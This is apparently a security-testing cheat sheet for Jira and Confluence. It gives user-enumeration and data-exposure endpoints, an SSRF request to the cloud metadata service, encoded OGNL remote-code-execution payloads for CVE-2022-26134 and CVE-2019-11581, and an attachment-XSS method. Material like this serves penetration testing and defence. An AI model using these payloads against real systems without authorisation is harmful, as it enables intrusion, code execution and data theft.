# 🔵 Atlassian (Jira & Confluence) Security Testing

## Overview

Jira and Confluence are widely used project management and wiki tools. Misconfigurations and CVEs in these platforms often lead to unauthenticated data access, SSRF, and RCE.

---

## Information Disclosure

```bash
# Exposed user lists
https://target.atlassian.net/rest/api/2/user/search?username=.
https://target.atlassian.net/rest/api/2/user/search?username=%40
https://target.atlassian.net/rest/api/2/groupuserpicker?query=a&maxResults=1000

# Server info
https://target.com/rest/api/2/serverInfo

# Confluence user list
https://target.com/rest/api/user/search?query=.

# Projects (may list private projects)
https://target.com/rest/api/2/project
```

---

## Anonymous Access Checks

```bash
# Check if Jira has anonymous access enabled
curl https://target.com/rest/api/2/issue/TEST-1

# Check Confluence anonymous access
curl https://target.com/rest/api/space

# If accessible without auth = misconfiguration
```

---

## Jira SSRF (CVE-2019-8451)

```bash
# Affects Jira < 8.4.0
curl "https://target.com/plugins/servlet/gadgets/makeRequest?url=http://169.254.169.254/latest/meta-data/"
```

---

## Confluence SSRF & Path Traversal CVEs

| CVE | Description |
|---|---|
| CVE-2021-26084 | Confluence OGNL injection → RCE (unauthenticated) |
| CVE-2022-26134 | Confluence OGNL injection → RCE (unauthenticated) |
| CVE-2023-22518 | Confluence improper authorization → Full instance takeover |
| CVE-2019-3396 | Confluence path traversal → RCE |

```bash
# CVE-2022-26134 – Unauthenticated RCE
curl -X GET "http://target.com/%24%7B%28%23a%3D%40org.apache.commons.lang.StringEscapeUtils%40escapeHtml4%28%23parameters.id%5B0%5D%29%2C%23a%29%7D/" \
  -d "id=id&\${id}"

# Use nuclei for automated detection
nuclei -u http://target.com -t cves/2022/CVE-2022-26134.yaml
nuclei -u http://target.com -t cves/2021/CVE-2021-26084.yaml
```

---

## Jira OGNL Injection (CVE-2019-11581)

```
# Affects Jira Server < 8.3.1
# Inject OGNL via Contact Administrators form
POST /secure/ContactAdministrators!default.jspa
subject=test%0A%24%7Bnew%20java.lang.ProcessBuilder%5B%5D%7B%22id%22%7D.start%28%29.text%7D
```

---

## Confluence Attachment Upload → XSS

```
# Upload an HTML file as an attachment
# Access it: /download/attachments/PAGE_ID/file.html
# Executes in context of Confluence domain
```

---

## Data Exposure via Dashboards

```bash
# Public Jira dashboards
https://target.com/secure/Dashboard.jspa

# Search all Jira issues (if anon access)
https://target.com/rest/api/2/search?jql=

# Confluence public spaces
https://target.com/rest/api/space?type=global
```

---

## Checklist

- [ ] Test anonymous access to REST APIs
- [ ] Enumerate users via `/rest/api/2/user/search`
- [ ] Check for SSRF via CVE-2019-8451
- [ ] Check Confluence version for CVE-2022-26134 (RCE)
- [ ] Check for CVE-2021-26084 (OGNL injection)
- [ ] Check for CVE-2023-22518 (improper authorization)
- [ ] Test for XSS via attachment upload
- [ ] Look for public project boards with sensitive content
- [ ] Run nuclei with Atlassian/Jira/Confluence templates

---

## References

- [HackTricks - Jira](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/jira)
- [Atlassian Security Advisories](https://confluence.atlassian.com/security)
- [CVE-2022-26134 PoC](https://github.com/W01fh4cker/CVE-2022-26134)
